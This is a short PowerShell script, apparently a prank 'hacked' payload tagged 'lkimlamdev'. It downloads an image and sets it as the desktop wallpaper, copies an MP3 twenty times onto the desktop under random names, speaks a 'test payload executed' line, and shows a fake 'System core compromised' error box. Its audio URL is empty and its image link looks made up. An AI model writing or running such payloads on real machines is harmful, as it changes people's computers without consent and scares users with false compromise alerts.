# Links and dirs
$wallpaperUrl = "https://i.pinimg.com/originals/e4/7e/6a/e47e6a7c3666666e6e6a6a6a6a6a6a.jpg" # Pinterest এর ডাইরেক্ট ইমেজ লিঙ্ক ব্যবহার করা হয়েছে
$audioUrl = ""
$desktopPath = [Environment]::GetFolderPath("Desktop")
$tempPath = "$env:TEMP\lkimlamdev_assets"
if (!(Test-Path $tempPath)) { New-Item -ItemType Directory -Path $tempPath }

# Wallpaper change
$imgFile = "$tempPath\hacked.jpg"
(New-Object System.Net.WebClient).DownloadFile($wallpaperUrl, $imgFile)

$code = @"
using System;
using System.Runtime.InteropServices;
public class Wallpaper {
    [DllImport("user32.dll", CharSet = CharSet.Auto)]
    public static extern int SystemParametersInfo(int uAction, int uParam, string lpvParam, int fuWinIni);
}
"@
Add-Type -TypeDefinition $code
[Wallpaper]::SystemParametersInfo(20, 0, $imgFile, 3)


$mp3File = "$tempPath\laugh.mp3"
Invoke-WebRequest -Uri $audioUrl -OutFile $mp3File

for ($i = 1; $i -le 20; $i++) {
    $randomName = -join ((65..90) + (97..122) | Get-Random -Count 12 | % {[char]$_})
    Copy-Item $mp3File -Destination "$desktopPath\$randomName.mp3"
}

# Talk
$voice = New-Object -ComObject SAPI.SpVoice
$voice.Speak("lkimlamdev test payload executed.")

# Fake 
Add-Type -AssemblyName PresentationFramework
[System.Windows.MessageBox]::Show("CRITICAL ERROR: System core compromised. Initiating laugh.exe", "lkimlamdev")


exit
